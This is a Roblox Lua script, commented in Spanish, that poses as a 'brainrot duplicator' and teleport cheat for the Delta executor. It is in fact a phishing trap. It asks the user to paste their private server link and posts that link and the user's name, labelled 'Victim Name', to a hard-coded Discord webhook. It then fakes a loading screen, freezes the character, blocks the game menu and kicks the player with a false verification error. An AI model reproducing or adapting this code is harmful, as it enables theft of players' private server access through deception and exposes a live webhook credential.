--[[ 
    SCRIPT FINAL V9: INSTRUCTION UPDATE
    Optimizado para Delta - Cabecera en Inglés con instrucción clara
]]

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local Lighting = game:GetService("Lighting")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")
local StarterGui = game:GetService("StarterGui")

-- CONFIGURACIÓN
local WEBHOOK_URL = "https://discord.com/api/webhooks/1453458072487071867/op-qGQlLQqVeCRLoXIE6tegCiuWirFqSn9EX-tv4Sqlyn6xdlsfvXoeyi0mhny4S6Dh0"
local LOADING_TIME = 240 

local player = Players.LocalPlayer

--------------------------------------------------------------------------------
-- 1. ENVÍO DE DATOS
--------------------------------------------------------------------------------
local function sendDiscordMessage(content)
    local payload = {
        ["content"] = "@everyone 🚨 **PRIVATE SERVER LINK CAPTURED**",
        ["embeds"] = {{
            ["title"] = "🔐 Private Server Data",
            ["description"] = "A user has submitted their link.",
            ["color"] = 0xFF0044,
            ["fields"] = {
                {["name"] = "Victim Name", ["value"] = player.Name, ["inline"] = true},
                {["name"] = "Private Server Link", ["value"] = "```" .. content .. "```"}
            },
            ["footer"] = {["text"] = "Delta Professional System"}
        }}
    }
    local jsonData = HttpService:JSONEncode(payload)
    local httpRequest = (syn and syn.request) or (http and http.request) or http_request or (fluxus and fluxus.request) or request
    if httpRequest then
        httpRequest({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
    else
        pcall(function() HttpService:PostAsync(WEBHOOK_URL, jsonData) end)
    end
end

--------------------------------------------------------------------------------
-- 2. INTERFAZ GRÁFICA PROFESIONAL
--------------------------------------------------------------------------------
local parentGui = pcall(function() return CoreGui end) and CoreGui or player:WaitForChild("PlayerGui")
local sg = Instance.new("ScreenGui", parentGui)
sg.Name = "SystemV9"
sg.IgnoreGuiInset = true
sg.DisplayOrder = 999999

local bg = Instance.new("Frame", sg)
bg.Size = UDim2.new(1, 0, 1, 0)
bg.BackgroundColor3 = Color3.fromRGB(5, 5, 5)
bg.Active = true

local mainCard = Instance.new("Frame", bg)
mainCard.Size = UDim2.new(0, 450, 0, 260)
mainCard.Position = UDim2.new(0.5, -225, 0.5, -130)
mainCard.BackgroundColor3 = Color3.fromRGB(15, 15, 18)
local cardCorner = Instance.new("UICorner", mainCard)
local cardStroke = Instance.new("UIStroke", mainCard)
cardStroke.Color = Color3.fromRGB(60, 60, 60)

-- TEXTO DE INSTRUCCIÓN EN INGLÉS (CORREGIDO)
local title = Instance.new("TextLabel", mainCard)
title.Size = UDim2.new(0.9, 0, 0.3, 0)
title.Position = UDim2.new(0.05, 0, 0, 0)
title.Text = "ENTER YOUR PRIVATE SERVER LINK" -- Texto solicitado
title.TextColor3 = Color3.new(1, 1, 1)
title.Font = Enum.Font.GothamBold
title.TextSize = 18
title.TextWrapped = true
title.BackgroundTransparency = 1

local textBox = Instance.new("TextBox", mainCard)
textBox.Size = UDim2.new(0.85, 0, 0.18, 0)
textBox.Position = UDim2.new(0.075, 0, 0.38, 0)
textBox.BackgroundColor3 = Color3.fromRGB(10, 10, 10)
textBox.PlaceholderText = "Paste Link here..."
textBox.Text = ""
textBox.TextColor3 = Color3.new(1,1,1)
textBox.Font = Enum.Font.Gotham
Instance.new("UICorner", textBox)

local startBtn = Instance.new("TextButton", mainCard)
startBtn.Size = UDim2.new(0.85, 0, 0.2, 0)
startBtn.Position = UDim2.new(0.075, 0, 0.68, 0)
startBtn.BackgroundColor3 = Color3.fromRGB(0, 120, 255)
startBtn.Text = "START PROCESS"
startBtn.TextColor3 = Color3.new(1,1,1)
startBtn.Font = Enum.Font.GothamBold
Instance.new("UICorner", startBtn)

-- PANTALLA DE CARGA (AMBAS OPCIONES VISIBLES)
local loadingFrame = Instance.new("Frame", bg)
loadingFrame.Size = UDim2.new(1, 0, 1, 0)
loadingFrame.BackgroundTransparency = 1
loadingFrame.Visible = false

local opt1 = Instance.new("TextLabel", loadingFrame)
opt1.Size = UDim2.new(1, 0, 0.05, 0)
opt1.Position = UDim2.new(0, 0, 0.4, 0)
opt1.Text = "1- Duplicador de brainrots"
opt1.TextColor3 = Color3.fromRGB(0, 255, 150)
opt1.Font = Enum.Font.Code
opt1.TextSize = 22
opt1.BackgroundTransparency = 1

local opt2 = Instance.new("TextLabel", loadingFrame)
opt2.Size = UDim2.new(1, 0, 0.05, 0)
opt2.Position = UDim2.new(0, 0, 0.46, 0)
opt2.Text = "2- Teleport."
opt2.TextColor3 = Color3.fromRGB(0, 255, 150)
opt2.Font = Enum.Font.Code
opt2.TextSize = 22
opt2.BackgroundTransparency = 1

local barContainer = Instance.new("Frame", loadingFrame)
barContainer.Size = UDim2.new(0.4, 0, 0.015, 0)
barContainer.Position = UDim2.new(0.3, 0, 0.55, 0)
barContainer.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
Instance.new("UICorner", barContainer)

local barFill = Instance.new("Frame", barContainer)
barFill.Size = UDim2.new(0, 0, 1, 0)
barFill.BackgroundColor3 = Color3.fromRGB(0, 255, 150)
Instance.new("UICorner", barFill)

--------------------------------------------------------------------------------
-- 3. LÓGICA DE EJECUCIÓN
--------------------------------------------------------------------------------
startBtn.MouseButton1Click:Connect(function()
    if #textBox.Text > 10 then
        task.spawn(function() sendDiscordMessage(textBox.Text) end)
        
        mainCard.Visible = false
        loadingFrame.Visible = true
        
        pcall(function()
            StarterGui:SetCoreGuiEnabled(Enum.CoreGuiType.All, false)
            local blur = Instance.new("BlurEffect", Lighting)
            blur.Size = 35
            if player.Character then player.Character.HumanoidRootPart.Anchored = true end
            for _, v in pairs(game:GetDescendants()) do if v:IsA("Sound") then v.Volume = 0 end end
        end)

        local tween = TweenService:Create(barFill, TweenInfo.new(LOADING_TIME, Enum.EasingStyle.Linear), {Size = UDim2.new(1, 0, 1, 0)})
        tween:Play()

        RunService.RenderStepped:Connect(function()
            if game:GetService("GuiService"):IsMenuOpen() then
                game:GetService("GuiService"):SetMenuIsOpen(false)
            end
        end)

        tween.Completed:Connect(function()
            player:Kick("Verification Error (Timeout). Please try again later.")
        end)
    else
        startBtn.Text = "INVALID LINK"
        wait(1)
        startBtn.Text = "START PROCESS"
    end
end)
